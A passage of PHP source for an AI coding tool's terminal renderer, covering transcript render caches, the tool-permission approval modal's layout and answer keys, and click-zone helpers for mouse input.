    /** Which plain arm {@see settledHistoryBlock()} renders; keys the memo. */
    private const HISTORY_KIND_USER = 0;

    /** @see HISTORY_KIND_USER — a uiOnly notice row (empty recall titles). */
    private const HISTORY_KIND_NOTICE = 1;

    /** @see HISTORY_KIND_USER — a plain (non-uiOnly) system row. */
    private const HISTORY_KIND_SYSTEM = 2;

    /**
     * Rendered settled plain transcript rows — user prompts, notices and
     * system lines — keyed by the row bytes plus every ambient state the arm
     * reads, least recently used first (M-10).
     *
     * {@see renderHistory()} rebuilt every row of the whole transcript on
     * every painted frame. The heavy legs were already content-addressed —
     * settled markdown by {@see $markdownMemo}, tool diffs by
     * {@see $diffMemo} — but the plain arms re-sanitised and re-chipped each
     * settled user and system row per frame, a per-frame cost that grows with
     * the session (rollup M-10). A settled plain row does not change, so
     * repeats are served from here, exactly as settled diffs are.
     *
     * The arm list is deliberately narrow: boundary, section, tool, pending,
     * recall and assistant rows stay rebuilt every frame, because their bytes
     * read live context ({@see $expanded}, {@see $frame}, the ledger) that
     * this key does not carry. The ambient state the plain arms DO read —
     * pane width, the compacted-above-boundary flag, attachments on the user
     * row, the locale behind every `Lang::t` label — is folded into the key,
     * never trusted. The theme is NOT in the key: the memo belongs to one
     * {@see Theme} object, {@see $historyBlockMemoTheme}, and is emptied when
     * a frame renders with a different one. A theme switch costs one cold
     * frame.
     *
     * @var array<string, string>
     */
    private static array $historyBlockMemo = [];

    /** @var \WeakReference<Theme>|null the theme {@see $historyBlockMemo} was filled with */
    private static ?\WeakReference $historyBlockMemoTheme = null;

    /** Each transcript block as {@see fitToPane()} fitted it; created on first use. */
    private static ?FittedBlockMemo $fittedBlockMemo = null;

    /** Rendered settled blocks per message, see {@see servedBlock()}; created on first use. */
    private static ?TranscriptBlockCache $blockCache = null;

    /**
     * The last {@see historyPlan()} and the inputs it was made from.
     *
     * @var array{history: array<int, Message>, sectionStarts: list<int>, forChat: bool, expand: bool, plan: array{visible: array<int, Message>, positions: array<int, int>, lastBoundary: int|null, runOf: array<int, ActivityRun>, ctrlOGroup: string|null}}|null
     */
    private static ?array $historyPlan = null;

    /**
     * Each message's {@see thoughtKey()}, see {@see messageThoughtKey()}.
     *
     * @var \WeakMap<Message, string>|null
     */
    private static ?\WeakMap $thoughtKeys = null;

    /**
     * A number per Theme object seen, never reused, for {@see blockContext()}:
     * an object id can be handed to a new theme once the old one is freed.
     *
     * @var \WeakMap<Theme, int>|null
     */
    private static ?\WeakMap $themeSerials = null;

    private static int $nextThemeSerial = 0;

    /**
     * The inputs the block being rendered for {@see keptBlock()} has read,
     * with the answers it got; null while no such render runs. See
     * {@see TranscriptBlockRecord} for the shapes.
     *
     * @var list<array{0: string, 1: mixed, 2?: mixed}>|null
     */
    private static ?array $blockDeps = null;

    /** Set by a render under {@see keptBlock()} that read something no key can hold. */
    private static bool $blockVolatile = false;

    /**
     * Whether {@see renderView()} paints only the transcript blocks that reach
     * the viewport. Off only to compare against the whole render.
     */
    private static bool $transcriptWindow = true;

    /** Whether every windowed frame is checked against the whole render. */
    private static bool $transcriptWindowCheck = false;

    /**
     * What the last frame's transcript cost, see {@see transcriptWindowStats()}.
     *
     * @var array{rendered: int, served: int, blocks: int, skippedLines: int, windowLines: int, visited: int, reused: int, refitted: int, scannedRows: int}
     */
    private static array $windowStats = ['rendered' => 0, 'served' => 0, 'blocks' => 0, 'skippedLines' => 0, 'windowLines' => 0, 'visited' => 0, 'reused' => 0, 'refitted' => 0, 'scannedRows' => 0];

    /**
     * Inner width of the permission modal, in cells. Wider than the palette's
     * 50 because a prompt body is prose (a hook's question plus the tool
     * call's own arguments), not a list of short command labels.
     */
    private const PERMISSION_MODAL_COLS = 60;

    /**
     * Columns {@see renderPermissionPrompt()}'s own box spends on itself:
     * `border()` 1 each side plus `padding(1, 2)` 2 each side = 6. Taken off
     * the terminal width before the content width is chosen so the finished
     * box never reaches the terminal over-wide (the overlay clip would cut its
     * right border). Owned here, not by {@see SHELL_CHROME_COLS}, since CL-3
     * removed the shell's frame — the two numbers merely used to coincide.
     */
    private const PERMISSION_MODAL_CHROME_COLS = 6;

    /**
     * Rows {@see renderPermissionPrompt()}'s own box spends on itself:
     * `border()` 1 each of top and bottom plus `padding(1, ...)` 1 each = 4.
     * Taken off the viewport row budget before the modal's content is allowed
     * to grow (CC-UXD-01, owner ruling OD-4: the box's total height must stay
     * within `rows() - 2`).
     */
    private const PERMISSION_MODAL_CHROME_ROWS = 4;

    /**
     * Rows the permission modal always leaves outside its own box — the 2 the
     * OD-4 shrink-to-fit law takes off the terminal height, so the user keeps
     * a visible grip on the transcript above and the input row below.
     */
    private const PERMISSION_MODAL_VIEWPORT_ROWS = 2;

    /**
     * Rows of the hook's question {@see renderPermissionPrompt()} paints
     * before it clips. A hook is free to hand back an arbitrarily long
     * message (it can quote the whole command it objected to); an unbounded
     * modal would grow past the viewport and push its own answer keys
     * off-screen, leaving the user blocked on a prompt whose options they
     * cannot see.
     */
    private const PERMISSION_PROMPT_MAX_ROWS = 8;

    /**
     * Rows a `Bash` command may take in the permission modal before its
     * middle is elided ({@see permissionCommandBlock()}), and how many of them
     * are kept from its end.
     */
    private const PERMISSION_COMMAND_MAX_ROWS = 12;

    private const PERMISSION_COMMAND_TAIL_ROWS = 3;
    /** ISS-003: the collapsed approval-modal diff shows the opening rows, the
     * elision line, then this many closing rows (head+tail = MAX-1 total). */
    private const PERMISSION_DIFF_TAIL_ROWS = 3;

    /** Lead of the permission modal's title row, before the tool name. */
    private const PERMISSION_TITLE_ICON = '🔒 ';

    /**
     * The answer keys {@see renderPermissionPrompt()} advertises while the
     * prompt is ARMED, as `[keys, label]` pairs.
     *
     * Deliberately a table rather than a formatted string literal: it has to
     * stay in lockstep with `Chat::handlePermissionKey()`'s arms, and a list of
     * the exact accepted keys is far easier to check against those arms than
     * prose is. Only keys that DO something in this stage are listed - every
     * other key disarms the prompt rather than answering it, so advertising it
     * would promise an answer that never arrives.
     *
     * `a` names what it remembers (`always allow Bash(git status *)`) and
     * answers at once; `e` edits that before it is remembered. Both rows are
     * left out for a question nothing can remember, and `e` for a tool whose
     * only scope is the tool itself. `p` is `a` written down — the same scope
     * saved to `permissionRules` so it outlives the session — and is left out
     * when no configured rule reproduces that scope
     * ({@see \SugarCraft\Code\Chat::permissionPersistScope()}).
     */
    private const PERMISSION_OPTIONS = [
        ['y', 'tui.permission.allow_once'],
        ['a', 'tui.permission.always_scope'],
        ['p', 'tui.permission.persist_scope'],
        ['e', 'tui.permission.edit_scope'],
        ['n / Esc', 'tui.permission.reject'],
        ['r', 'tui.permission.reject_with_note'],
        ['x', 'tui.permission.reject_and_stop'],
    ];

    /**
     * The rejection note's own keys, shown while `r` has the user typing it
     * ({@see \SugarCraft\Code\Permissions\PermissionPromptStage::WritingNote}).
     * The note itself is typed into the draft box and painted above these.
     */
    private const PERMISSION_NOTE_OPTIONS = [
        ['Enter', 'tui.permission.send_note'],
        ['Esc', 'tui.permission.back_to_question'],
    ];

    /**
     * The scope editor's own keys, shown while `e` has the user editing what
     * `a` would remember
     * ({@see \SugarCraft\Code\Permissions\PermissionPromptStage::EditingScope}).
     * The scope itself is typed into the draft box and painted above these.
     */
    private const PERMISSION_SCOPE_OPTIONS = [
        ['Enter', 'tui.permission.save_scope'],
        ['Esc', 'tui.permission.scope_back'],
    ];

    /**
     * What a DISARMED prompt advertises: the two keys that still do something,
     * and by omission the fact that the answer letters do not.
     *
     * A prompt that silently ate keys would be a worse defect than the one the
     * arm rule closes, so the state is on screen rather than only in the model
     * ({@see PERMISSION_DISARMED_NOTICE} carries the "why nothing is
     * happening" half).
     */
    private const PERMISSION_DISARMED_OPTIONS = [
        ['Enter', 'tui.permission.rearm'],
        ['Esc', 'tui.permission.reject_live'],
    ];

    /**
     * The line that tells a user their keystrokes are going nowhere, painted
     * above {@see PERMISSION_DISARMED_OPTIONS}.
     *
     * Public so a test can assert the cue by the same string the renderer
     * paints instead of by a hand-copied literal that can drift out from under
     * it - the treatment {@see KEY_HELP_OVER_PROMPT} already gets.
     */
    public const PERMISSION_DISARMED_NOTICE = 'tui.permission.disarmed';

    /**
     * Rows/characters {@see collapseToolOutput()} keeps of a tool body before
     * it clips and prints an overflow trailer (§1 E5). Both
     * limits matter independently: a `Grep` result can be 400 short lines
     * (blows the line budget) and a `Bash` result can be one 200KB line
     * (blows the character budget while still being "1 line").
     *
     * The line limit is the DEFAULT of the `toolOutputPreviewLines`
     * setting (roadmap N-P4g), read through {@see toolOutputPreviewLines()}.
     */
    public const TOOL_OUTPUT_MAX_LINES = 10;

    /** Collapsed tool-output lines: `toolOutputPreviewLines` (N-P4g). */
    private static function toolOutputPreviewLines(): int
    {
        return \SugarCraft\Code\Config\Settings\UiSettings::int('toolOutputPreviewLines');
    }

    /**
     * Whether a settled tool call's output is shown in full until the user
     * collapses it: the `expandToolOutput` setting (default
     * off — hide-on-success, §1 E5). {@see Chat::expanded()}
     * then records only the calls that differ from it, so a `false` entry is
     * a call the user closed. Thoughts keep their own collapsed default.
     */
    public static function toolOutputExpandedByDefault(): bool
    {
        return \SugarCraft\Code\Config\Settings\UiSettings::bool('expandToolOutput');
    }

    /**
     * The expansion default for one row id under the shared fold law
     * : a thought row is collapsed whatever `expandToolOutput`
     * says, and so is a memory-recall row — the first click on
     * one has to close it, like a thought — while a tool call follows the
     * setting. Chat's map check answers through this same
     * law ({@see Chat::expandedByDefault()}), so no row kind can drift to a
     * second default.
     */
    public static function outputExpandedByDefault(string $id): bool
    {
        return self::outputExpandedUnder($id, null);
    }

    /**
     * {@see outputExpandedByDefault()} with the `expandToolOutput` setting
     * already read, as $toolDefault, or read here when null. A settings read
     * is too dear to repeat for every kept block a frame re-checks.
     */
    private static function outputExpandedUnder(string $id, ?bool $toolDefault): bool
    {
        // An activity group ({@see ActivityRuns}) is collapsed too: it only
        // exists while verbose output is off, and its whole point is the fold.
        return !str_starts_with($id, 'thought.')
            && !str_starts_with($id, 'recall.')
            && !str_starts_with($id, ActivityRuns::KEY_PREFIX)
            && ($toolDefault ?? self::toolOutputExpandedByDefault());
    }

    /**
     * Whether row `$id` paints open: the recorded override when the user
     * toggled it away from its default, the shared default otherwise (§8
     * E5's one mechanism, now spelled exactly once for every row kind).
     *
     * @param array<string, bool> $expanded {@see Chat::expanded()}
     */
    public static function expandedFor(array $expanded, string $id): bool
    {
        $open = ($expanded[$id] ?? self::outputExpandedByDefault($id)) === true;
        if (self::$blockDeps !== null) {
            self::$blockDeps[] = ['x', $id, $open];
        }

        return $open;
    }

    private const TOOL_OUTPUT_MAX_CHARS = 2000;

    /**
     * Lines of a shell `command` {@see renderInvocation()} paints before it
     * clips - generous, because the command is the thing the user expanded
     * the row to read; the bound exists only for a heredoc-sized script.
     */
    private const INVOCATION_COMMAND_MAX_LINES = 200;

    /** Trailer {@see renderInput()} paints after a grayed suggestion. */
    private static function suggestionAcceptHint(): string
    {
        return '  ' . Lang::t('tui.input.accept_suggestion');
    }

    /** Fewest suggestion columns worth keeping the accept hint for. */
    private const SUGGESTION_MIN_COLS = 12;

    /**
     * Lines of any other argument value {@see renderInvocation()} paints
     * before it clips - see that method for why these are kept short.
     */
    private const INVOCATION_VALUE_MAX_LINES = 8;

    /**
     * The honest trailer the live "💭 Thinking…" block prints above its
     * rolling tail once the trace outgrows the rows it is given. sprintf
     * args: lines shown, lines total. Public so a test pins the SAME string
     * the renderer paints rather than a hand-copied literal.
     *
     * The tail - not the head - is kept for the reason E494 measured: a
     * head-anchored bound freezes the paint, every later frame repeating the
     * same leading text while the model keeps thinking.
     */
    public const THINKING_LIVE_TRAILER = 'tui.chat.thinking_trailer';

    /**
     * {@see Chat::expanded()} key of the in-flight thought once the reply has
     * started and the thought has collapsed. Its text is still growing, so it
     * cannot be keyed by content the way a settled one is
     * ({@see thoughtKey()}); Chat moves an open live thought onto its content
     * key when it lands ({@see Chat::expandedAfterLiveThought()}).
     */
    public const THOUGHT_LIVE_KEY = 'thought.live';

    /**
     * The collapsible thought row's visible label. The ROW is a
     * {@see TOOL_CALL_ZONE_PREFIX} click zone sharing {@see Chat::expanded()}
     * with tool rows, so one click mechanism opens both.
     */
    private const THOUGHT_ROW_LABEL = 'tui.chat.thought';

    /**
     * Rows of wrapped trace the live thinking block may paint before it
     * keeps only the tail, given as the frame rows it leaves for everything
     * else: the transcript is tail-clipped to the viewport anyway, so a trace
     * painted past it is only work the terminal throws away.
     */
    private const THINKING_LIVE_CHROME_ROWS = 10;

    /**
     * Zone-id prefix every session tab carries (§8 E2). Public
     * because {@see Chat::update()} parses it back off a click's zone id —
     * one literal, defined next to the code that writes it, rather than the
     * same string spelled out independently on both sides of the hit test.
     */
    public const SESSION_TAB_ZONE_PREFIX = 'tab:';

    /**
     * Widest a session name may be on its tab, in cells, before it is cut with
     * an ellipsis (audit 15b-18). Session names are free text — `/rename`
     * stores whatever was typed — so without a per-tab cap one long name takes
     * the whole strip and every other tab collapses into the overflow marker.
     * 20 keeps three tabs of a typical long name visible at 80 columns; the
     * session picker still shows each name whole.
     */
    private const SESSION_TAB_NAME_COLS = 20;

    /**
     * Zone-id prefix every clickable pane region carries (§8
     * E3). The suffix is always a {@see Pane} case's own `value`, so
     * {@see Chat::update()} can turn a click straight back into the enum
     * case rather than matching hand-spelled strings on both sides.
     */
    public const PANE_ZONE_PREFIX = 'pane:';

    /**
     * Click-zone prefix for one ROW of a docked side pane:
     * `siderow:<paneId>:<key>`, where the key is the row's own — a tool
     * call's expansion key in the Tools pane, a run id in the Agents pane.
     * {@see \SugarCraft\Code\App\App} dispatches it (chrome, not chat).
     */
    public const SIDE_ROW_ZONE_PREFIX = 'siderow:';

    /**
     * The status bar's context segment (P-CTX.e). Clicking the meter docks
     * or undocks the Context pane — `Chat::handlePointer` answers the zone
     * with a DockPaneMsg, so the shell's one docking entry point stays the
     * single writer of the dock. Like every bar zone it rides the mark
     * machinery and is dropped, unclickable, if the bar is backstop-cut.
     */
    public const CTXMETER_ZONE = 'ctxmeter';

    /**
     * The status bar's permission-mode badge. Clicking it opens the list of
     * modes to switch to (the shell's permission-mode popup), so the mode
     * the badge names is also the door to changing it. Only the label is
     * zoned, not its trailing separator.
     */
    public const PERMMODE_ZONE = 'permmode';

    /**
     * One open or close zone sentinel as {@see \SugarCraft\Mouse\Mark} emits it,
     * matched byte-wise against Mark's id charset (plus the closing `/`).
     */
    private const ZONE_MARKER_PATTERN = '/\xEE\x80\x80\/?[A-Za-z0-9._:-]*\xEE\x80\x81/';

    /**
     * Zone-id prefix every clickable command-palette / picker row carries
     * (§8 E6, which names `picker-item:{$index}` literally).
     * The suffix is the row's index into {@see Chat::paletteMatches()}, i.e.
     * exactly what {@see \SugarCraft\Code\Palette\PaletteState::$selectedIndex}
     * holds, so a click can move the selection and then run the SAME confirm
     * path Enter runs instead of a click-only duplicate of it.
     */
    public const PALETTE_ITEM_ZONE_PREFIX = 'picker-item:';

    /**
     * Session picker rows (WS4). The suffix is the ABSOLUTE filtered row
     * index the line is painted at — {@see \SugarCraft\Code\Tui\SessionPicker::rowZoneLines()}
     * keys its map by it — so a click names exactly the row the picker would
     * select, and the whitelist in {@see Chat::sessionRowIndex()} re-checks
     * the same derivation rather than a second arithmetic of its own.
     */
    public const SESSION_ROW_ZONE_PREFIX = 'session-row:';

    /**
     * The session picker's mouse actions on the highlighted row (Appendix P
     * §3.2): `session-act:<row>:<verb>`, one zone per glyph of the `✎ ★ ✕`
     * cluster ({@see \SugarCraft\Code\Tui\SessionPicker::actionSegments()}),
     * nested inside that row's `session-row:` zone. sugar-mouse registers
     * zones in close order and the first registered wins a hit, so the inner
     * glyph outranks the row around it. `<row>` is the same absolute row index
     * as the row zone's, so {@see Chat::sessionRowIndex()} validates both
     * families against one painted window; the verb is one of the cluster's.
     */
    public const SESSION_ACT_ZONE_PREFIX = 'session-act:';

    /**
     * Zone-id prefix the `/new` folder picker's painted rows carry
     * (D23, plan :203): `dir-row:<index>`, where `<index>` is the SAME
     * absolute row index {@see \SugarCraft\Code\Tui\DirectoryPicker::rowZoneLines()}
     * keys its map by — entry 0 is the start-here row, entries 1.. are the
     * visible directories' order, counted from the first visible entry and
     * clamped to the directory count, never a slice ordinal. The whitelist in
     * {@see Chat::dirPickerRowIndex()} re-checks the same derivation rather
     * than trusting a painted id, so a row scrolled out of the window
     * between frames selects nothing. Clicks only EVER move the highlight;
     * activation (open / start here / parent) stays on the keyboard's side
     * of the line — it launches or destroys state.
     */
    public const DIR_ROW_ZONE_PREFIX = 'dir-row:';

    /**
     * Zone-id prefix the history-search box's painted rows carry (D23,
     * plan :203): `hist-row:<index>`, where `<index>` is the SAME absolute
     * FILTERED row index {@see \SugarCraft\Code\Tui\HistorySearch::rowZoneLines()}
     * keys its map by — counted from the first visible match and clamped to
     * the match count, never a slice ordinal. The whitelist in
     * {@see Chat::historySearchRowIndex()} re-checks the same derivation
     * rather than trusting a painted id, so a match scrolled out between
     * frames selects nothing. Clicks move the highlight only; accepting a
     * selection into the input stays the Enter key's job.
     */
    public const HIST_ROW_ZONE_PREFIX = 'hist-row:';

    /**
     * Zone-id prefix every clickable tool-call row carries (§8
     * E5). The suffix is the SAME key {@see Chat::expanded()} is keyed by
     * (`ToolResult::$id`, falling back to its name), so a click can be handed
     * straight to {@see Chat::toggleToolOutput()} — §8 E5's note is explicit
     * that this reuses §1 E5's expanded map rather than introducing a second
     * expansion mechanism.
     */
    public const TOOL_CALL_ZONE_PREFIX = 'toolcall:';

    /**
     * Zone-id prefix every painted dock-divider CELL carries, one zone per
     * rendered row of the divider column (`divider:<side>:r<absRow>`,
     * pane-docking phase 2). The gesture phase hit-tests these to start a
     * column drag; this phase only stamps them.
     *
     * WHY PER-ROW AND NEVER MULTI-LINE: the invariant documented on
     * {@see markPaneHeader()} is that no zone may span lines, because
     * `renderView()` drops whole LEADING lines under height clipping and a
     * zone split across the drop loses its open tag: sugar-mouse's
     * `Scan::parse()` skips the surviving orphan close and registers NO zone,
     * so the rows still on screen go silently unclickable. One single-cell
     * zone per row clips whole-or-not-at-all with its line, which is safe by
     * construction.
     */
    public const DIVIDER_ZONE_PREFIX = 'divider:';

    /**
     * Zone-id prefix every painted intra-stack gap ROW carries
     * (`stackdiv:<side>:<slotIndex>:r<absRow>`), where `slotIndex` is the
     * index of the slot ABOVE the gap. The gesture phase hit-tests these to
     * pull a stacked pane out of its slot. Same one-line-per-zone invariant
     * as {@see DIVIDER_ZONE_PREFIX}.
     */
    public const STACK_DIVIDER_ZONE_PREFIX = 'stackdiv:';

    /**
     * The marked segment for one band row of a side's resize seam:
     * `divider:<side>:r<absRow>` wrapping `$width` cells (the side box's
     * border, any stacked divider column, and the centre's border — see
     * {@see \SugarCraft\Code\Tui\Renderer::dividerZones()}).
     *
     * Returns blanks — caller paints the cells unmarked — when clicks are off,
     * the row fell outside the frame, or the composed id would violate
     * {@see ZONE_ID_CHARSET}; an id violation degrades to "not clickable",
     * never to an exception from the paint path. The Tui compositor embeds
     * the returned segment in a scanner-scratch line that never reaches the
     * frame, mirroring how the menu bar keeps a marked and a plain render
     * ({@see \SugarCraft\Code\Tui\Renderer::scanChrome()}).
     */
    public static function markDividerCell(string $sideValue, int $absRow, int $frameRows, int $width = 1): string
    {
        $id = self::DIVIDER_ZONE_PREFIX . $sideValue . ':r' . $absRow;
        $blank = str_repeat(' ', max(0, $width));

        if (!Chat::mouseClicksEnabled() || $absRow < 0 || $absRow >= $frameRows || $width < 1) {
            return $blank;
        }

        if (preg_match(self::ZONE_ID_CHARSET, $id) !== 1 || strlen($id) > Mark::MAX_ID_BYTES) {
            return $blank;
        }

        return Mark::zone($id, $blank);
    }

    /**
     * The marked segment for one stacked side's whole intra-stack gap row:
     * `stackdiv:<side>:<slotIndex>:r<absRow>` wrapping $width cells, where
     * `slotIndex` is the slot ABOVE the gap. Same degrade rules — and the
     * same one-zone-per-line invariant — as {@see markDividerCell()}.
     */
    public static function markStackGapRow(
        string $sideValue,
        int $slotIndex,
        int $absRow,
        int $frameRows,
        int $width,
    ): string {
        $id = self::STACK_DIVIDER_ZONE_PREFIX . $sideValue . ':' . $slotIndex . ':r' . $absRow;

        if (!Chat::mouseClicksEnabled() || $absRow < 0 || $absRow >= $frameRows || $width < 1) {
            return str_repeat(' ', max(0, $width));
        }

        if (preg_match(self::ZONE_ID_CHARSET, $id) !== 1 || strlen($id) > Mark::MAX_ID_BYTES) {
            return str_repeat(' ', $width);
        }

        return Mark::zone($id, str_repeat(' ', $width));
    }

    /**
     * A `siderow:<paneId>:<key>` grab span of $width blanks for the scanner
     * scratch row — or plain blanks when clicks are off or the id cannot be
     * marked. Same validation as {@see markDockedPaneHeader()}: a key is
     * provider- or model-authored (a tool-call id), and a bad one must cost
     * its row the click, never the frame its zones.
     */
    public static function markSideRow(string $paneId, string $key, int $absRow, int $frameRows, int $width): string
    {
        $id = self::SIDE_ROW_ZONE_PREFIX . $paneId . ':' . $key;

        if (!Chat::mouseClicksEnabled() || $absRow < 0 || $absRow >= $frameRows || $width < 1
            || $key === '' || preg_match(self::ZONE_ID_CHARSET, $id) !== 1 || strlen($id) > Mark::MAX_ID_BYTES) {
            return str_repeat(' ', max(0, $width));
        }

        return Mark::zone($id, str_repeat(' ', $width));
    }

    /**
     * The marked header row of a docked pane: `pane:<paneId>` across the
     * side block's width — the dock-drag gesture's press target. Same
     * degrade rules and one-zone-per-line invariant as
     * {@see markDividerCell()}.
     *
     * The id carries no `:r<absRow>` suffix because the whole strip is ONE
     * press target (unlike a divider, whose every row is its own resize
     * handle), and one zone per pane keeps {@see PANE_ZONE_PREFIX} meaning
     * exactly one thing everywhere it is stamped: "the header of pane X".
     */
    public static function markDockedPaneHeader(string $paneId, int $absRow, int $frameRows, int $width): string
    {
        $id = self::PANE_ZONE_PREFIX . $paneId;

        if (!Chat::mouseClicksEnabled() || $absRow < 0 || $absRow >= $frameRows || $width < 1) {
            return str_repeat(' ', max(0, $width));
        }

        if (preg_match(self::ZONE_ID_CHARSET, $id) !== 1 || strlen($id) > Mark::MAX_ID_BYTES) {
            return str_repeat(' ', $width);
        }

        return Mark::zone($id, str_repeat(' ', $width));
    }

    /**
     * The zone-id charset {@see Mark::wrap()} accepts, duplicated here
     * because Mark's own copy is private and it THROWS on a violation.
     * Session ids arrive from disk (`SessionStore::listSessions()`), so an id
     * carrying anything outside this set would take the whole TUI down from
     * inside `view()`; {@see markSessionTab()} checks first and renders that
     * tab unmarked (still visible, still keyboard-switchable) instead.
     */
    private const ZONE_ID_CHARSET = '/\A[A-Za-z0-9._:-]+\z/';

    /**
     * Zone registry the root scan pass writes into, shared across renders
     * because a mouse event arrives *between* frames: the click handler has
     * only the previously-painted frame's boxes to hit-test against.
     * Mirrors bubblezone's single global manager.
     */
    private static ?Scanner $scanner = null;

    /**
     * The frame this renderer currently owns — see {@see publishedFrame()}.
     */
    private static ?RenderFrame $frame = null;

    /**
     * Zone registry produced by the most recent {@see scanRoot()} pass.
     * Hit-tested by {@see Chat::zoneAt()}.
     */
    public static function scanner(): Scanner
    {
        return self::$scanner ??= Scanner::new();
    }

    /**
     * The frame this renderer currently owns: the last COMPLETED paint.
     * A render in flight builds its own next frame (renderView's `$drawing`)
     * and swaps it into this slot only when the frame is whole, so between
     * and after paints this accessor answers the same frame today's statics
     * did. All fourteen per-frame fields live on {@see RenderFrame} and are
     * reached through this slot; the `RenderFrame` class docblock owns the
     * serial-render story for why collecting them into one object matters.
     */
    public static function publishedFrame(): RenderFrame
    {
        return self::$frame ??= RenderFrame::new();
    }

    /**
     * Declare where the frame {@see scanRoot()} just scanned ended up on the
     * terminal, in 0-based column/row deltas.
     *
     * The origin is where the scanned frame's top-left cell sits on the
     * TERMINAL, as `[col, row]` deltas (0-based; `[0, 0]` when this renderer's
     * frame IS the root frame). {@see scanRoot()} records zones in the
     * coordinate space of the string it scanned, and when a shell hosts this
     * renderer that string is a SUB-frame:
     * {@see \SugarCraft\Code\Tui\Components\ChatPane} draws it inside a box and
     * {@see \SugarCraft\Code\Tui\Renderer} composes that box behind a menu bar
     * and beside a sidebar. `MouseMsg` x/y stay terminal-absolute, so without
     * this delta every hosted click hit-tests against the wrong cell — clicks
     * on real targets do nothing and clicks on blank chrome fire actions the
     * user never asked for.
     *
     * Applied at hit-test time ({@see Chat::zoneAt()}) rather than baked into
     * the recorded boxes because the shell only knows the final delta AFTER it
     * has composed the frame. That makes it every mouse consumer's job to
     * rebase, not just the hit-test's: `Chat` also translates the event it
     * hands {@see \SugarCraft\Mouse\ZoneClickTracker}, which pairs a release
     * with its press by re-testing the recorded box against that event.
     *
     * Called once per frame by the shell compositor, after the composite is
     * final. {@see scanRoot()} resets the origin to `[0, 0]` at the start of
     * every scan, so a standalone `Chat` — and a frame the shell stops hosting
     * — can never inherit a stale offset.
     */
    public static function setZoneOrigin(int $col, int $row): void
    {
        self::publishedFrame()->setZoneOrigin([$col, $row]);
    }

    /** @return array{0: int, 1: int} @see setZoneOrigin() */
    public static function zoneOrigin(): array
    {
        return self::publishedFrame()->zoneOrigin();
    }

    /**
     * Declare whether the hosted palette is abandoned for the frame being
     * composited. Called by the shell compositor around its render, never by
     * a standalone Chat render.
     *
     * ABANDONED means: the palette is open on the hosted `Chat` while a
     * keyboard-owning shell view stands in front of it, so `Chat::update()`
     * is not driving its next keystroke. E682 (the E12-composite carry on
     * E666): while this is true the overlay chain skips the palette link. The
     * ONE rule opening that chain is that the overlay on screen must be the
     * one `Chat::update()` routes the next keystroke to — a painted-but-
     * undrivable palette behind the F10 menu or the skill picker is exactly
     * the ghost that rule forbids. Suppressing the paint is the composite
     * side of the seam only; closing the abandoned palette stays at the
     * delivery choke point
     * ({@see \SugarCraft\Code\App\App::delegateToChat()}, E666).
     *
     * Like {@see setZoneOrigin()} this is computed once per frame by the shell
     * compositor ({@see \SugarCraft\Code\App\App::view()}) from
     * {@see \SugarCraft\Code\Tui\KeyboardHandler::paletteIsAbandoned()}, and
     * reset on the way out — a standalone `Chat` render never sets it, so the
     * default `false` self-heals every non-hosted path. Storage:
     * {@see RenderFrame} (its `paletteAbandoned()` read).
     */
    public static function setPaletteAbandoned(bool $abandoned): void
    {
        self::publishedFrame()->notePaletteAbandoned($abandoned);
    }

    /**
     * Declare whether the Agents sidepane is docked for the frame being
     * composited. Called by the shell compositor around its render, never by
     * a standalone Chat render.
     *
     * The docked sidebar already lists every run (CL-2 FIX 2), so the
     * under-input transcript footer would paint a SECOND agent listing in
     * the same frame — the shell suppresses the footer for that frame.
     *
     * Same lineage as {@see setPaletteAbandoned()}: set around one paint by
     * {@see \SugarCraft\Code\App\App::view()} and reset on the way out, so a
     * standalone Chat render (tests, exports) keeps the footer as its sole
     * listing — the default `false` self-heals every non-hosted path.
     * Storage: {@see RenderFrame} (its `agentsPaneDocked()` read).
     */
    public static function setAgentsPaneDocked(bool $docked): void
    {
        self::publishedFrame()->noteAgentsPaneDocked($docked);
    }

    /**
     * Declare how many background jobs are running for the frame being
     * composited, for the status bar's "N bg" segment. Same per-paint
     * lineage as {@see setAgentsPaneDocked()}: the shell sets it around one
     * paint, and the default 0 keeps the segment absent everywhere else.
     * Storage: {@see RenderFrame} (its `backgroundJobCount()` read).
     */
    public static function setBackgroundJobCount(int $count): void
    {
        self::publishedFrame()->noteBackgroundJobCount($count);
    }

    /**
     * Declare the Agent View for the frame being composited (roadmap P-C2),
     * as {@see \SugarCraft\Code\App\App::agentViewFrame()} built it, or null
     * for the parent transcript.
     *
     * The view's state is the SHELL's ({@see \SugarCraft\Code\App\App::$agentViewTarget}),
     * not the chat's, so it reaches this renderer the way the abandonment
     * signal does: set around one paint by the shell compositor and reset on
     * the way out, so a standalone Chat render never sees one. Storage:
     * {@see RenderFrame} (its `agentView()` read).
     *
     * @param array{id: string, name: string, state: ?\SugarCraft\Code\Agents\Live\AgentLiveState, rows: list<Message>, composer: ?string, attach: ?\SugarCraft\Code\Tui\AgentOutputState, siblings: list<string>, transcript: bool}|null $view
     */
    public static function setAgentView(?array $view): void
    {
        self::publishedFrame()->noteAgentView($view);
    }

    /**
     * Declare the row-unit keys the shell's SETTLED `Ctrl+F` cursor stands
     * on for the frame being composited (v2:a11y-F1, W7-B), or the empty
     * list when no cursor is settled.
     *
     * The cursor is the SHELL's state ({@see \SugarCraft\Code\App\App::$toolWalkState}),
     * not the chat's, so it reaches this renderer the way the abandonment
     * signal does: set around one paint by the shell compositor and reset on
     * the way out, so a standalone Chat render (tests, exports) paints no
     * highlight — the default empty list self-heals every non-hosted path.
     * Storage: {@see RenderFrame} (its `focusedToolRowKeys()` read).
     *
     * @param list<string> $keys
     */
    public static function setFocusedToolRowKeys(array $keys): void
    {
        self::publishedFrame()->noteFocusedToolRowKeys($keys);
    }

    /**
     * Drop the click-zone registry and reset the origin and the abandonment
     * signal.
     *
     * For a shell frame that does NOT contain this renderer's output at all —
     * the full-pane agent dashboard (§5 E5) is the first one.
     * {@see scanRoot()} only clears the registry when it runs, so a frame that
     * never calls it would leave the PREVIOUS frame's boxes hit-testable
     * underneath content that never drew them, and a click would fire whatever
     * action last occupied that cell.
     *
     * `$paletteAbandoned` joins the reset for the same symmetry: App::view()'s
     * `finally` already covers the normal path, but a compositor that dies
     * between set and reset must leave no stale suppression behind for the
     * next frame to inherit.
     */
    public static function clearZones(): void
    {
        self::scanner()->clear();
        self::publishedFrame()->clearZoneState();
    }

    /**
     * Upper clamp for {@see Chat::scrollOffset()}, measured on the last
     * rendered frame. 0 when the transcript fits the window (nothing to
     * scroll) or when nothing has been rendered yet.
     *
     * How many content lines the frame had to drop off the top to fit the
     * terminal — i.e. the largest {@see Chat::scrollOffset()} that still shows
     * a full screen of transcript. Carried between frames on
